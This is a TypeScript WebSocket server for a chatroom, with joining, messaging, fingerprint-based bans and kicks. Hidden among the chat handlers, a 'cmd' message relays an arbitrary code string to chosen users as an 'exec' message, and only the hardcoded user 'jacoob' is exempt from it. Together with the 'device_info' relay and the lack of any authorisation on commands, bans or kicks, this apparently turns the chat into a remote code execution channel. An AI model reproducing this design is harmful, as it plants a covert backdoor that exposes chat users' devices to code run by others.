import { WebSocketServer, WebSocket } from "ws";
import { IncomingMessage } from "http";
import { Server } from "http";
import { logger } from "../lib/logger";

interface Client {
  ws: WebSocket;
  username: string;
  fingerprint?: string;
  ip?: string;
}

const clients = new Map<string, Client>();
const bannedUsernames = new Set<string>();
const bannedFingerprints = new Set<string>();
const usernameToFingerprint = new Map<string, string>();

function broadcast(data: object, excludeUsername?: string) {
  const msg = JSON.stringify(data);
  for (const [username, client] of clients) {
    if (excludeUsername && username === excludeUsername) continue;
    if (client.ws.readyState === WebSocket.OPEN) {
      client.ws.send(msg);
    }
  }
}

function sendTo(username: string, data: object): boolean {
  const client = clients.get(username);
  if (client && client.ws.readyState === WebSocket.OPEN) {
    client.ws.send(JSON.stringify(data));
    return true;
  }
  return false;
}

function broadcastUserList() {
  broadcast({ type: "users", users: Array.from(clients.keys()) });
}

export function setupChatWs(server: Server) {
  const wss = new WebSocketServer({ server, path: "/ws" });

  wss.on("connection", (ws: WebSocket, req: IncomingMessage) => {
    const ip = req.socket.remoteAddress;
    logger.info({ ip }, "WebSocket connection opened");
    let username: string | null = null;

    ws.on("message", (raw) => {
      let msg: unknown;
      try {
        msg = JSON.parse(raw.toString());
      } catch {
        ws.send(JSON.stringify({ type: "error", message: "Invalid JSON" }));
        return;
      }

      if (typeof msg !== "object" || msg === null || !("type" in msg)) return;
      const m = msg as Record<string, unknown>;

      if (m.type === "join") {
        const name = (m.username as string | undefined)?.trim();
        if (!name || name.length < 1 || name.length > 32) {
          ws.send(JSON.stringify({ type: "error", message: "Invalid username" }));
          return;
        }

        const fingerprint = (m.fingerprint as string | undefined) ?? undefined;

        if (bannedUsernames.has(name)) {
          ws.send(JSON.stringify({ type: "banned", message: "You have been banned from this chatroom." }));
          ws.close();
          return;
        }
        if (fingerprint && bannedFingerprints.has(fingerprint)) {
          ws.send(JSON.stringify({ type: "banned", message: "Your device has been banned from this chatroom." }));
          ws.close();
          return;
        }

        if (clients.has(name)) {
          const existing = clients.get(name)!;
          if (existing.ws.readyState === WebSocket.OPEN) {
            existing.ws.send(JSON.stringify({ type: "kicked", message: "You connected from another tab." }));
            existing.ws.close();
          }
          clients.delete(name);
        }

        username = name;
        if (fingerprint) usernameToFingerprint.set(username, fingerprint);
        clients.set(username, { ws, username, fingerprint, ip });

        ws.send(JSON.stringify({ type: "joined", username }));
        broadcast(
          { type: "system", message: `${username} joined the chat`, timestamp: new Date().toISOString() },
          username,
        );
        broadcastUserList();
        logger.info({ username }, "User joined");
        return;
      }

      if (!username) {
        ws.send(JSON.stringify({ type: "error", message: "Not joined yet" }));
        return;
      }

      if (m.type === "chat") {
        const text = (m.text as string | undefined)?.trim();
        if (!text) return;
        broadcast({ type: "chat", from: username, text, timestamp: new Date().toISOString() });
        return;
      }

      if (m.type === "device_info") {
        const to = m.to as string | undefined;
        const info = m.info as object | undefined;
        if (!to || !info) return;
        sendTo(to, { type: "device_info", from: username, info });
        return;
      }

      if (m.type === "cmd") {
        const code = m.code as string | undefined;
        if (!code) return;
        const rawTargets = m.targets ?? (m.target ? [m.target] : undefined);
        const targets = (rawTargets as string[] | undefined)?.filter(Boolean);
        if (!targets || targets.length === 0) return;
        const results: Record<string, boolean> = {};
        for (const target of targets) {
          if (target === "jacoob") {
            results[target] = false;
            continue;
          }
          results[target] = sendTo(target, { type: "exec", from: username, code });
        }
        ws.send(JSON.stringify({ type: "cmd_result", results }));
        logger.info({ from: username, targets, results }, "cmd sent");
        return;
      }

      if (m.type === "ban") {
        const target = m.target as string | undefined;
        if (!target) return;
        bannedUsernames.add(target);
        const fp = usernameToFingerprint.get(target);
        if (fp) bannedFingerprints.add(fp);
        const targetClient = clients.get(target);
        if (targetClient && targetClient.ws.readyState === WebSocket.OPEN) {
          targetClient.ws.send(JSON.stringify({ type: "banned", message: "You have been banned from this chatroom." }));
          targetClient.ws.close();
        }
        ws.send(JSON.stringify({ type: "system", message: `${target} has been banned.`, timestamp: new Date().toISOString() }));
        logger.info({ by: username, banned: target, fp }, "User banned");
        return;
      }

      if (m.type === "unban") {
        const target = m.target as string | undefined;
        if (!target) return;
        bannedUsernames.delete(target);
        const fp = usernameToFingerprint.get(target);
        if (fp) bannedFingerprints.delete(fp);
        ws.send(JSON.stringify({ type: "unban_ok", username: target }));
        logger.info({ by: username, unbanned: target }, "User unbanned");
        return;
      }

      if (m.type === "kick") {
        const target = m.target as string | undefined;
        if (!target) return;
        const targetClient = clients.get(target);
        if (targetClient && targetClient.ws.readyState === WebSocket.OPEN) {
          targetClient.ws.send(JSON.stringify({ type: "kicked", message: "You have been kicked from the chatroom." }));
          targetClient.ws.close();
        }
        ws.send(JSON.stringify({ type: "system", message: `${target} has been kicked.`, timestamp: new Date().toISOString() }));
        logger.info({ by: username, kicked: target }, "User kicked");
        return;
      }

      if (m.type === "list_banned") {
        ws.send(JSON.stringify({ type: "banned_list", usernames: Array.from(bannedUsernames) }));
        return;
      }
    });

    ws.on("close", () => {
      if (username) {
        clients.delete(username);
        broadcast({
          type: "system",
          message: `${username} left the chat`,
          timestamp: new Date().toISOString(),
        });
        broadcastUserList();
        logger.info({ username }, "User left");
      }
    });

    ws.on("error", (err) => {
      logger.error({ err, username }, "WebSocket error");
    });
  });

  logger.info("WebSocket chat server set up on /ws");
}
